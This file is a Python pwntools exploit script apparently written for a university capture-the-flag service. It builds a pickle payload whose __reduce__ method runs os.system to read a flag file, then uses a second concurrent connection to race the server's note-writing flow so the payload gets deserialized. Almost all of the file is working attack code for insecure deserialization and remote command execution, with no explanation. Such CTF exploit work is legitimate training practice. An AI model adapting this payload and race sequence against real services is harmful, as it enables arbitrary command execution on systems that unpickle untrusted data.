#!/usr/bin/env python3
from multiprocessing import Process
from pwn import remote
import os
import pickle

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25653

USERNAME = b"Cris"

# Helper Class
class Note(object):
    def __init__(self, name, content):
        self.name = name
        self.content = content

    def __str__(self):
        return "Note '%s': %s" % (self.name, self.content)
    
    def __reduce__(self):
        return (os.system, ("cat /home/ctf/flag",))

    
RAW_BYTES = pickle.dumps(Note("myname", "mycontent")) + b"\n"

def child_do_full_write(note_name: bytes, note_content: bytes):

    io = remote(HOST, PORT)

    io.recvuntil(b"Username: ")
    io.sendline(USERNAME)

    io.recvuntil(b">>> ")
    io.sendline(b"1")

    io.recvuntil(b">>> ")
    io.sendline(b"1")

    io.recvuntil(b"note_name: ")
    io.sendline(note_name)

    io.recvuntil(b"note_content: ")
    io.sendline(note_content)

    io.close()
    print("[child] closed connection")


def main():
    note_name = b"abcde"
    note_content = RAW_BYTES

    io_main = remote(HOST, PORT)
    try:
        response = io_main.recvuntil(b"Username: ")
        print("[main] got:", response.decode(errors='ignore'))

        io_main.sendline(USERNAME)

        response = io_main.recvuntil(b">>> ")
        print("[main] got:", response.decode(errors='ignore'))

        io_main.sendline(b"0")
        print("[main] sent first '0' (note type)")

        p = Process(target=child_do_full_write, args=(note_name, note_content))
        p.start()
        print("[main] started child process, pid =", p.pid)
        
        p.join()
        print("[main] child finished")

        response = io_main.recvuntil(b">>> ")
        print("[main] got after child:", response.decode(errors='ignore'))

        io_main.sendline(b"0")
        response = io_main.recvuntil(b"note_name: ")
        print("[main] got:", response.decode(errors='ignore'))

        io_main.sendline(note_name)

        rest = io_main.recvall()
        print("[main] final response:\n", rest.decode(errors='ignore'))

    finally:
        io_main.close()
        print("[main] closed main connection")


if __name__ == "__main__":
    main()